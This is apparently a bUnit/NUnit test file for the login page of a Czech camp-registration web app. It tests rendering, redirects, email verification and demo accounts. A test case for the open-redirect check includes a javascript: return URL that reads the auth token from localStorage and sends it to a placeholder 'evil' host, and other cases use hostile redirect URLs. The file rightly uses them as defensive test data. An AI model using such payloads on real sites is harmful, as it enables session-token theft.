using System.Linq;
using Bunit;
using Tabormat.Frontend.Pages.Auth;
using Tabormat.Frontend.Store.Auth;
using Tabormat.Shared.DTOs;
using Tabormat.Shared.Enums;
using Fluxor;
using Microsoft.AspNetCore.Components;
using Microsoft.Extensions.DependencyInjection;
using NUnit.Framework;
using Tabormat.Frontend.Tests.TestDoubles;
using Tabormat.Frontend.Services;

namespace Tabormat.Frontend.Tests.Pages.Auth;

[TestFixture]
public class LoginTests
{
    private BunitContext _ctx = null!;
    private FakeInstanceFeatures _features = null!;
    private FakeState<AuthState> _authState = null!;
    private RecordingDispatcher _dispatcher = null!;

    [SetUp]
    public void SetUp()
    {
        _ctx = new BunitContext();
        _features = new FakeInstanceFeatures();
        _ctx.Services.AddSingleton<IInstanceFeatures>(_features);
        _authState = new FakeState<AuthState>(new());
        _dispatcher = new RecordingDispatcher();

        _ctx.Services.AddSingleton<IState<AuthState>>(_authState);
        _ctx.Services.AddSingleton<IDispatcher>(_dispatcher);
        // The code entry of an unverified account (D-059).
        _apiClient = new FakeEmailVerificationApiClient();
        _ctx.Services.AddSingleton<Tabormat.Frontend.ApiClient.ITabormatApiClient>(_apiClient);
        // The link to the first-run setup (the setup is closed unless a test opens it).
        _setup = new FakeSetupAvailability();
        _ctx.Services.AddSingleton<Tabormat.Frontend.Services.ISetupAvailability>(_setup);
    }

    private FakeEmailVerificationApiClient _apiClient = null!;
    private FakeSetupAvailability _setup = null!;

    [TearDown]
    public void TearDown()
    {
        _ctx.Dispose();
    }

    // A new instance has no account: while its first-run setup is open the login points to it, otherwise it says nothing about it.
    [Test]
    public void WhileTheSetupIsOpen_TheLoginLinksToIt()
    {
        _setup.Open = true;

        var cut = _ctx.Render<Login>();

        Assert.That(cut.Find("a[data-setup-link]").GetAttribute("href"), Is.EqualTo("/setup"));
    }

    // Nobody has an account on a new instance yet, so the way to the setup comes before the form, not after the links under it (UX review).
    [Test]
    public void WhileTheSetupIsOpen_TheNoticeStandsAboveTheForm()
    {
        _setup.Open = true;

        var cut = _ctx.Render<Login>();

        cut.Find("[data-setup-notice]");
        Assert.That(cut.Markup.IndexOf("data-setup-notice", StringComparison.Ordinal),
            Is.LessThan(cut.Markup.IndexOf("<form", StringComparison.Ordinal)), "the form follows the notice");
    }

    [Test]
    public void ASetUpInstance_HasNoLinkToTheSetupOnTheLogin()
    {
        _setup.Open = false;

        var cut = _ctx.Render<Login>();

        Assert.That(cut.FindAll("[data-setup-notice], a[href='/setup']"), Is.Empty);
    }

    // A13: browsers and password managers need the purpose of the inputs (WCAG 1.3.5).
    [Test]
    public void Inputs_DeclareTheirAutocompletePurpose()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Find("input[type='email']").GetAttribute("autocomplete"), Is.EqualTo("username"));
        Assert.That(cut.Find("input[type='password']").GetAttribute("autocomplete"), Is.EqualTo("current-password"));
    }

    // B-072: a user whose session the server ended learns why they are on the login page; the note may arrive after the
    // redirect (SessionEndedAction is dispatched asynchronously), so the page follows the store.
    [Test]
    public void SessionExpired_SaysWhy_EvenWhenTheStoreChangesAfterTheRedirect()
    {
        var cut = _ctx.Render<Login>();
        Assert.That(cut.FindAll("[data-session-expired]"), Is.Empty, "a visitor or a user who logged out sees nothing");

        _authState.SetState(new AuthState { IsStoreInitialized = true, SessionExpired = true });

        cut.WaitForAssertion(() => Assert.That(cut.Find("[data-session-expired] p").TextContent.Trim(),
            Is.EqualTo("Platnost přihlášení vypršela, přihlaste se prosím znovu.")));
    }

    // ============================================================
    // RENDERING & STRUCTURE
    // ============================================================

    [Test]
    public void RendersLoginHeading()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Přihlášení"));
    }

    // The card title is the page's h1 (PublicLayout's logo is a link, not a heading).
    [Test]
    public void LoginHeading_IsTheH1()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Find("h1").TextContent.Trim(), Is.EqualTo("Přihlášení"));
    }

    // Regression: the browser's native validation bubbles (in its own language) appeared before the Czech messages.
    [Test]
    public void Form_DisablesNativeBrowserValidation()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Find("form").HasAttribute("novalidate"), Is.True);
    }

    [Test]
    public void RendersSubheading()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Zadejte své přihlašovací údaje"));
    }

    // UX review M4: on the way to the consent page of an AI connection the sign-in says why.
    [TestCase("/pripojeni-ai", "Přihlaste se k účtu, ke kterému chcete připojit AI aplikaci.")]
    [TestCase("/pripojeni-ai?x=1", "Přihlaste se k účtu, ke kterému chcete připojit AI aplikaci.")]
    [TestCase("/ai-asistent", "Zadejte své přihlašovací údaje")]
    [TestCase("/pripojeni-ai-jinam", "Zadejte své přihlašovací údaje")]
    [TestCase("//evil.example/pripojeni-ai", "Zadejte své přihlašovací údaje")]
    public void Subheading_SaysWhy_OnTheWayToTheConsentPageOfAnAiConnection(string returnUrl, string expected)
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", returnUrl));

        var cut = _ctx.Render<Login>();

        Assert.That(cut.Find("[data-login-subtitle]").TextContent.Trim(), Is.EqualTo(expected));
    }

    [Test]
    public void RendersEmailInput()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("E-mail"));
        Assert.That(cut.Markup, Does.Contain("vas@email.cz"));
    }

    [Test]
    public void RendersPasswordInput()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Heslo"));
        Assert.That(cut.Markup, Does.Contain("Zadejte heslo"));
    }

    [Test]
    public void RendersPasswordInputAsTypePassword()
    {
        var cut = _ctx.Render<Login>();

        var passwordInput = cut.FindAll("input[type='password']");
        Assert.That(passwordInput.Count, Is.GreaterThanOrEqualTo(1));
    }

    [Test]
    public void RendersSubmitButton()
    {
        var cut = _ctx.Render<Login>();

        var button = cut.Find("button[type='submit']");
        Assert.That(button, Is.Not.Null);
        Assert.That(button.TextContent, Does.Contain("Přihlásit se"));
    }

    // ============================================================
    // NAVIGATION LINKS
    // ============================================================

    [Test]
    public void RendersForgotPasswordLink()
    {
        var cut = _ctx.Render<Login>();

        var link = cut.Find("a[href='/auth/forgot-password']");
        Assert.That(link, Is.Not.Null);
        Assert.That(link.TextContent, Does.Contain("Zapomněli jste heslo?"));
    }

    [Test]
    public void RendersRegisterLink()
    {
        var cut = _ctx.Render<Login>();

        var links = cut.FindAll("a").Where(a => a.TextContent.Contains("Zaregistrujte se")).ToList();
        Assert.That(links, Has.Count.EqualTo(1));
        Assert.That(links[0].GetAttribute("href"), Is.EqualTo("/auth/register"));
    }

    [Test]
    public void RendersRegisterPrompt()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Nemáte účet?"));
    }

    // ============================================================
    // ERROR DISPLAY
    // ============================================================

    [Test]
    public void DoesNotShowErrorAlert_WhenNoError()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Not.Contain("role=\"alert\""));
    }

    [Test]
    public void ShowsErrorAlert_WhenErrorMessagePresent()
    {
        _authState.SetStateWithoutNotify(new AuthState { ErrorMessage = "Neplatný e-mail nebo heslo" });

        var cut = _ctx.Render<Login>();

        var alert = cut.Find("[role='alert']");
        Assert.That(alert, Is.Not.Null);
        Assert.That(alert.TextContent, Does.Contain("Neplatný e-mail nebo heslo"));
    }

    [Test]
    public void ShowsServerErrorMessage()
    {
        _authState.SetStateWithoutNotify(new AuthState { ErrorMessage = "Chyba serveru. Zkuste to prosím znovu." });

        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Chyba serveru"));
    }

    [Test]
    public void ShowsConnectionErrorMessage()
    {
        _authState.SetStateWithoutNotify(new AuthState { ErrorMessage = "Nepodařilo se připojit k serveru." });

        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Nepodařilo se připojit k serveru."));
    }

    // ============================================================
    // LOADING STATE
    // ============================================================

    [Test]
    public void ShowsLoadingText_WhenIsLoading()
    {
        _authState.SetStateWithoutNotify(new AuthState { IsLoading = true });

        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Přihlašování..."));
    }

    [Test]
    public void HidesLoginText_WhenIsLoading()
    {
        _authState.SetStateWithoutNotify(new AuthState { IsLoading = true });

        var cut = _ctx.Render<Login>();

        var button = cut.Find("button[type='submit']");
        Assert.That(button.TextContent, Does.Not.Contain("Přihlásit se"));
    }

    [Test]
    public void ShowsSpinner_WhenIsLoading()
    {
        _authState.SetStateWithoutNotify(new AuthState { IsLoading = true });

        var cut = _ctx.Render<Login>();

        var spinner = cut.Find("button[type='submit'] .animate-spin");
        Assert.That(spinner, Is.Not.Null);
    }

    [Test]
    public void SubmitButtonDisabled_WhenIsLoading()
    {
        _authState.SetStateWithoutNotify(new AuthState { IsLoading = true });

        var cut = _ctx.Render<Login>();

        var button = cut.Find("button[type='submit']");
        Assert.That(button.HasAttribute("disabled"), Is.True);
    }

    [Test]
    public void SubmitButtonEnabled_WhenNotLoading()
    {
        var cut = _ctx.Render<Login>();

        var button = cut.Find("button[type='submit']");
        Assert.That(button.HasAttribute("disabled"), Is.False);
    }

    [Test]
    public void InputsDisabled_WhenIsLoading()
    {
        _authState.SetStateWithoutNotify(new AuthState { IsLoading = true });

        var cut = _ctx.Render<Login>();

        var inputs = cut.FindAll("input");
        foreach (var input in inputs)
        {
            Assert.That(input.HasAttribute("disabled"), Is.True,
                $"Input '{input.GetAttribute("type")}' should be disabled during loading");
        }
    }

    // ============================================================
    // FORM SUBMISSION
    // ============================================================

    [Test]
    public void DispatchesLoginAction_OnValidSubmit()
    {
        var cut = _ctx.Render<Login>();

        cut.Find("input[type='email']").Input("test@example.cz");
        cut.Find("input[type='password']").Input("heslo123");
        cut.Find("form").Submit();

        Assert.That(_dispatcher.DispatchedActions, Has.Count.EqualTo(1));
        Assert.That(_dispatcher.DispatchedActions[0], Is.TypeOf<LoginAction>());
    }

    [Test]
    public void DispatchesLoginAction_WithCorrectEmail()
    {
        var cut = _ctx.Render<Login>();

        cut.Find("input[type='email']").Input("uzivatel@email.cz");
        cut.Find("input[type='password']").Input("tajneheslo");
        cut.Find("form").Submit();

        var action = (LoginAction)_dispatcher.DispatchedActions[0];
        Assert.That(action.Email, Is.EqualTo("uzivatel@email.cz"));
    }

    [Test]
    public void DispatchesLoginAction_WithCorrectPassword()
    {
        var cut = _ctx.Render<Login>();

        cut.Find("input[type='email']").Input("user@test.cz");
        cut.Find("input[type='password']").Input("mojeheslo123");
        cut.Find("form").Submit();

        var action = (LoginAction)_dispatcher.DispatchedActions[0];
        Assert.That(action.Password, Is.EqualTo("mojeheslo123"));
    }

    [Test]
    public void DoesNotDispatch_WhenEmailEmpty()
    {
        var cut = _ctx.Render<Login>();

        cut.Find("input[type='password']").Input("heslo123");
        cut.Find("form").Submit();

        Assert.That(_dispatcher.DispatchedActions, Is.Empty);
    }

    [Test]
    public void DoesNotDispatch_WhenPasswordEmpty()
    {
        var cut = _ctx.Render<Login>();

        cut.Find("input[type='email']").Input("test@example.cz");
        cut.Find("form").Submit();

        Assert.That(_dispatcher.DispatchedActions, Is.Empty);
    }

    // ============================================================
    // REDIRECT AFTER LOGIN
    // ============================================================

    [TestCase(TeamRole.Leader)]
    [TestCase(TeamRole.Viewer)]
    public void TeamMember_StartsInTheCampList_EvenWithAnOwnerReturnUrl(TeamRole role)
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", "/organizer/inbox"));
        _ctx.Render<Login>();

        _authState.SetState(new AuthState { IsAuthenticated = true, Role = "Organizer", TeamRole = role, UserId = Guid.NewGuid() });

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "organizer/camps"));
    }

    [Test]
    public void RedirectsOrganizer_ToDashboard()
    {
        var organizerId = Guid.NewGuid();
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Organizer",
            OrganizerId = organizerId,
            UserId = Guid.NewGuid(),
            Email = "org@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/organizer/dashboard"));
    }

    [Test]
    public void RedirectsParent_ToCamps()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Parent",
            UserId = Guid.NewGuid(),
            Email = "parent@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/parent/camps"));
    }

    [Test]
    public void RedirectsAdmin_ToTheAiAssistant()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Admin",
            UserId = Guid.NewGuid(),
            Email = "admin@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/ai-asistent"));
    }

    [Test]
    public void RedirectsToReturnUrl_WhenProvided()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        // SupplyParameterFromQuery requires setting via NavigationManager
        var uri = nav.GetUriWithQueryParameter("returnUrl", "/organizer/123/camps");
        nav.NavigateTo(uri);

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Organizer",
            OrganizerId = Guid.NewGuid(),
            UserId = Guid.NewGuid(),
            Email = "org@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/organizer/123/camps"));
    }

    [TestCase("https://tabormat-login.example/session-expired")]
    [TestCase("//tabormat-login.example/session-expired")]
    [TestCase("/\\tabormat-login.example")]
    [TestCase("javascript:fetch('//evil/?t='+localStorage.getItem('authToken'))")]
    [TestCase("/\t/tabormat-login.example")]
    public void IgnoresUnsafeReturnUrl_RedirectsToRoleDashboard(string returnUrl)
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", returnUrl));

        _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Organizer",
            OrganizerId = Guid.NewGuid(),
            UserId = Guid.NewGuid(),
            Email = "org@test.cz"
        });

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "organizer/dashboard"));
    }

    // A12: a return URL that is itself a visitor page (login, registration ...) kept the filled login form on screen after
    // a successful login. The user goes to the home page of his role instead.
    [TestCase("/auth/login")]
    [TestCase("/auth/login?returnUrl=%2Forganizer%2Fdashboard")]
    [TestCase("/auth/register")]
    [TestCase("/auth/forgot-password")]
    [TestCase("/auth/reset-password#token=x")]
    [TestCase("/AUTH/LOGIN/")]
    public void ReturnUrlThatIsAVisitorPage_RedirectsToRoleHome(string returnUrl)
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", returnUrl));
        _ctx.Render<Login>();

        _authState.SetState(new AuthState { IsAuthenticated = true, Role = "Parent", UserId = Guid.NewGuid(), Email = "p@test.cz" });

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "parent/camps"));
    }

    [Test]
    public void ReturnUrlToAnotherAuthPage_ThatNeedsASignIn_IsHonoured()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", "/auth/change-password"));
        _ctx.Render<Login>();

        _authState.SetState(new AuthState { IsAuthenticated = true, Role = "Parent", UserId = Guid.NewGuid() });

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "auth/change-password"));
    }

    [Test]
    public void OpenedWhileSignedIn_RedirectsAtOnce()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        _authState.SetStateWithoutNotify(new AuthState { IsAuthenticated = true, Role = "Admin", UserId = Guid.NewGuid() });

        _ctx.Render<Login>();

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "ai-asistent"));
    }

    [Test]
    public void OpeningLogin_ClearsErrorLeftByEarlierAttempt()
    {
        _authState.SetStateWithoutNotify(new AuthState { ErrorMessage = "E-mail je již registrován" });

        _ctx.Render<Login>();

        Assert.That(_dispatcher.DispatchedActions.OfType<ClearAuthErrorAction>().Count(), Is.EqualTo(1));
    }

    [Test]
    public void RegisterLink_DropsUnsafeReturnUrl()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo(nav.GetUriWithQueryParameter("returnUrl", "https://evil.example"));

        var cut = _ctx.Render<Login>();

        var link = cut.FindAll("a").First(a => a.TextContent.Contains("Zaregistrujte se"));
        Assert.That(link.GetAttribute("href"), Is.EqualTo("/auth/register"));
    }

    [Test]
    public void RedirectsUnknownRole_ToLogin()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = "Unknown",
            UserId = Guid.NewGuid(),
            Email = "unknown@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/auth/login"));
    }

    [Test]
    public void RegisterLink_IncludesReturnUrl_WhenReturnUrlProvided()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        var uri = nav.GetUriWithQueryParameter("returnUrl", "/parent/camps/123/apply");
        nav.NavigateTo(uri);

        var cut = _ctx.Render<Login>();

        var link = cut.FindAll("a").First(a => a.TextContent.Contains("Zaregistrujte se"));
        Assert.That(link.GetAttribute("href"), Does.Contain("/auth/register?returnUrl="));
        Assert.That(link.GetAttribute("href"), Does.Contain("%2Fparent%2Fcamps%2F123%2Fapply"));
    }

    [Test]
    public void RegisterLink_NoReturnUrl_WhenNotProvided()
    {
        var cut = _ctx.Render<Login>();

        var link = cut.FindAll("a").First(a => a.TextContent.Contains("Zaregistrujte se"));
        Assert.That(link.GetAttribute("href"), Is.EqualTo("/auth/register"));
    }

    [Test]
    public void RedirectsNullRole_ToLogin()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();

        var cut = _ctx.Render<Login>();

        _authState.SetState(new AuthState
        {
            IsAuthenticated = true,
            Role = null,
            UserId = Guid.NewGuid(),
            Email = "norole@test.cz"
        });

        Assert.That(nav.Uri, Does.Contain("/auth/login"));
    }

    // ============================================================
    // STATE CHANGE REACTIVITY
    // ============================================================

    [Test]
    public void UpdatesUI_WhenErrorMessageAppears()
    {
        var cut = _ctx.Render<Login>();

        // Initially no error
        Assert.That(cut.Markup, Does.Not.Contain("role=\"alert\""));

        // Simulate error state change
        _authState.SetState(new AuthState { ErrorMessage = "Neplatný e-mail nebo heslo" });
        cut.Render();

        Assert.That(cut.Find("[role='alert']").TextContent, Does.Contain("Neplatný e-mail nebo heslo"));
    }

    [Test]
    public void UpdatesUI_WhenLoadingStarts()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.Markup, Does.Contain("Přihlásit se"));
        Assert.That(cut.Markup, Does.Not.Contain("Přihlašování..."));

        _authState.SetState(new AuthState { IsLoading = true });
        cut.Render();

        Assert.That(cut.Markup, Does.Contain("Přihlašování..."));
    }

    // ============================================================
    // DISPOSE
    // ============================================================

    // The page listens to AuthState for the login result; once disposed it must not keep that subscription.
    [Test]
    public async Task Dispose_UnsubscribesFromAuthState()
    {
        _ctx.Render<Login>();
        Assert.That(_authState.SubscriberCount, Is.EqualTo(2), "the page and the card of the demo accounts in it");

        await _ctx.DisposeComponentsAsync();

        Assert.That(_authState.SubscriberCount, Is.Zero);
    }

    // ============================================================
    // UNVERIFIED E-MAIL (D-059)
    // ============================================================

    private const string NotVerified = "Váš e-mail zatím není ověřený. Zadejte kód, který jsme vám poslali, nebo si pošlete nový.";

    private (IRenderedComponent<Login> Cut, FakeEmailVerificationApiClient Api) LoginOfAnUnverifiedAccount(string email = "ceka@rodic.cz")
    {
        var api = _apiClient;
        var cut = _ctx.Render<Login>();
        cut.Find("input[type='email']").Input(email);
        cut.Find("input[type='password']").Input("heslo12345");
        cut.Find("form").Submit();
        // LoginFailureAction(…, EmailNotVerified: true): the right password of an unverified account (403).
        _authState.SetState(new AuthState { ErrorMessage = NotVerified, EmailNotVerified = true });
        cut.Render();
        return (cut, api);
    }

    [Test]
    public void UnverifiedAccount_ShowsTheCodeEntryForTheTypedEmail_InsteadOfTheLoginForm()
    {
        var (cut, _) = LoginOfAnUnverifiedAccount();

        var screen = cut.Find("[data-login-verification]");
        Assert.Multiple(() =>
        {
            Assert.That(cut.FindAll("h1").Select(h => h.TextContent.Trim()), Is.EqualTo(new[] { "Ověřte svůj e-mail" }));
            Assert.That(screen.TextContent, Does.Contain("ceka@rodic.cz"));
            Assert.That(screen.QuerySelector("[role='alert']")!.TextContent, Does.Contain(NotVerified));
            Assert.That(cut.FindAll("input[type='password']"), Is.Empty);
            Assert.That(cut.FindAll("[data-resend-code]"), Has.Count.EqualTo(1));
        });
    }

    [Test]
    public void UnverifiedAccount_TheCodeOfTheEmail_SignsIn()
    {
        var (cut, api) = LoginOfAnUnverifiedAccount();

        cut.Find("[data-email-verification] input").Input("654321");
        cut.Find("[data-email-verification] form").Submit();

        Assert.That(api.VerifyRequests.Single().Email, Is.EqualTo("ceka@rodic.cz"));
        Assert.That(api.VerifyRequests.Single().Password, Is.EqualTo("heslo12345"), "the password of the login goes with the code");
        Assert.That(_dispatcher.DispatchedActions.OfType<EmailVerifiedAction>().Count(), Is.EqualTo(1));
    }

    // The code from the registration may have expired: „Poslat nový kód“ asks for a new one for the typed e-mail.
    [Test]
    public void UnverifiedAccount_SendNewCode_ShowsTheServersAnswer()
    {
        var (cut, api) = LoginOfAnUnverifiedAccount();

        cut.Find("[data-resend-code]").Click();

        Assert.That(api.ResendRequests.Single().Email, Is.EqualTo("ceka@rodic.cz"));
        Assert.That(cut.Find("[data-verification-info]").TextContent, Does.Contain(api.ResendMessage));
    }

    [Test]
    public void UnverifiedAccount_BackToLogin_ClearsTheState()
    {
        var (cut, _) = LoginOfAnUnverifiedAccount();
        _dispatcher.DispatchedActions.Clear();

        cut.Find("[data-login-back]").Click();

        Assert.That(_dispatcher.DispatchedActions.OfType<ClearAuthErrorAction>().Count(), Is.EqualTo(1));
    }

    // Signed in by the code: the same destination as after a login.
    [Test]
    public void UnverifiedAccount_SignedInByTheCode_GoesHome()
    {
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        LoginOfAnUnverifiedAccount();

        _authState.SetState(new AuthState { IsAuthenticated = true, Role = "Parent", UserId = Guid.NewGuid() });

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "parent/camps"));
    }

    // ============================================================
    // THE PUBLIC DEMO
    // ============================================================

    private static DemoInfoResponse Demo() => new()
    {
        Accounts =
        [
            new DemoAccountResponse { Label = "Pořadatel (Táborníci z Vysočiny)", Role = Tabormat.Shared.Enums.UserRole.Organizer, Email = "poradatel@tabormat.test", Password = "tabormat-demo" },
            new DemoAccountResponse { Label = "Rodič s přihláškou k doplnění", Role = Tabormat.Shared.Enums.UserRole.Parent, Email = "rodic4@tabormat.test", Password = "tabormat-demo" },
        ],
    };

    [Test]
    public void OnTheDemo_TheCardOfTheAccounts_StandsAboveTheForm_WithTheirSignIns()
    {
        _features.Demo = Demo();

        var cut = _ctx.Render<Login>();

        var accounts = cut.FindAll("[data-demo-account]");
        Assert.Multiple(() =>
        {
            Assert.That(cut.Find("[data-demo-accounts] h2").TextContent, Is.EqualTo("Ukázkové účty"));
            Assert.That(accounts.Select(a => a.QuerySelector("[data-demo-email]")!.TextContent), Is.EqualTo(new[] { "poradatel@tabormat.test", "rodic4@tabormat.test" }));
            Assert.That(accounts.Select(a => a.QuerySelector("[data-demo-password]")!.TextContent), Is.All.EqualTo("tabormat-demo"));
            Assert.That(cut.FindAll("button[data-demo-fill]").Select(b => b.GetAttribute("aria-label")),
                Is.EqualTo(new[] { "Vyplnit účet Pořadatel (Táborníci z Vysočiny)", "Vyplnit účet Rodič s přihláškou k doplnění" }));
            Assert.That(cut.Markup.IndexOf("data-demo-accounts", StringComparison.Ordinal),
                Is.LessThan(cut.Markup.IndexOf("<form", StringComparison.Ordinal)), "the form follows the card");
        });
    }

    // „Vyplnit“ fills the form and signs nobody in: the visitor presses „Přihlásit se“, which sends what was filled.
    [Test]
    public void Fill_PutsTheAccountIntoTheForm_WithoutSigningIn()
    {
        _features.Demo = Demo();
        var cut = _ctx.Render<Login>();

        cut.FindAll("button[data-demo-fill]")[1].Click();

        Assert.Multiple(() =>
        {
            Assert.That(cut.Find("input[type='email']").GetAttribute("value"), Is.EqualTo("rodic4@tabormat.test"));
            Assert.That(cut.Find("input[type='password']").GetAttribute("value"), Is.EqualTo("tabormat-demo"));
            Assert.That(_dispatcher.DispatchedActions, Is.Empty, "nothing is sent before the visitor signs in");
        });

        cut.Find("form").Submit();

        var login = (LoginAction)_dispatcher.DispatchedActions.Single();
        Assert.That((login.Email, login.Password), Is.EqualTo(("rodic4@tabormat.test", "tabormat-demo")));
    }

    // On a laptop (1366 × 768) and a phone „Přihlásit se“ sits below the fold under the card of the accounts: after „Vyplnit“ the focus goes to it,
    // so the browser brings it into view and Enter signs in. bUnit leaves the reference of an element inside the EditForm unnamed in the markup,
    // so which element got the focus checks the demo e2e spec (toBeFocused, toBeInViewport at 1366 × 768).
    [Test]
    public void Fill_MovesTheFocus_OnlyWhenTheVisitorFills()
    {
        _features.Demo = Demo();
        var cut = _ctx.Render<Login>();
        Assert.That(_ctx.JSInterop.Invocations.Where(i => i.Identifier.EndsWith("focus", StringComparison.Ordinal)), Is.Empty, "opening the page moves no focus");

        cut.FindAll("button[data-demo-fill]")[0].Click();

        _ctx.JSInterop.VerifyFocusAsyncInvoke();
    }

    [Test]
    public void AnOrdinaryInstance_HasNoCardOfDemoAccounts()
    {
        var cut = _ctx.Render<Login>();

        Assert.That(cut.FindAll("[data-demo-accounts]"), Is.Empty);
    }

    private IRenderedComponent<Login> OpenWithAccount(string email)
    {
        _ctx.Services.GetRequiredService<NavigationManager>().NavigateTo($"/auth/login?demoAccount={Uri.EscapeDataString(email)}&returnUrl=%2Fparent%2Fapplications");
        return _ctx.Render<Login>();
    }

    // A page without a sign-in form (registration, access denied …) names the account in the address; its password comes from the accounts of the demo.
    [Test]
    public void TheAccountOfTheAddress_IsFilledIn_WithTheFocusOnTheSignIn_AndTheReturnKept()
    {
        _features.Demo = Demo();

        var cut = OpenWithAccount("Rodic4@tabormat.test");

        Assert.Multiple(() =>
        {
            Assert.That(cut.Find("input[type='email']").GetAttribute("value"), Is.EqualTo("rodic4@tabormat.test"));
            Assert.That(cut.Find("input[type='password']").GetAttribute("value"), Is.EqualTo("tabormat-demo"));
            Assert.That(_dispatcher.DispatchedActions, Is.Empty, "the visitor signs in, not the address");
        });
        _ctx.JSInterop.VerifyFocusAsyncInvoke();

        cut.Find("form").Submit();
        _authState.SetState(new AuthState { IsAuthenticated = true, Role = "Parent", UserId = Guid.NewGuid() });

        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "parent/applications"));
    }

    [Test]
    public void AnAddressWithAnotherEmail_FillsNothing()
    {
        _features.Demo = Demo();

        var cut = OpenWithAccount("nekdo@example.cz");

        Assert.That(cut.FindAll("input").Select(i => i.GetAttribute("value")), Is.All.Null.Or.Empty);
    }

    [Test]
    public void OutsideTheDemo_TheAccountOfTheAddress_FillsNothing()
    {
        var cut = OpenWithAccount("rodic4@tabormat.test");

        Assert.That(cut.FindAll("input").Select(i => i.GetAttribute("value")), Is.All.Null.Or.Empty);
    }

    // The way through the forgotten password keeps where the sign-in returns to, as the registration does.
    [Test]
    public void TheLinkToTheForgottenPassword_KeepsTheReturnUrl()
    {
        _ctx.Services.GetRequiredService<NavigationManager>().NavigateTo("/auth/login?returnUrl=%2Fparent%2Fapplications");

        var cut = _ctx.Render<Login>();

        Assert.That(cut.FindAll("a").Select(a => a.GetAttribute("href")), Does.Contain("/auth/forgot-password?returnUrl=%2Fparent%2Fapplications"));
    }
}
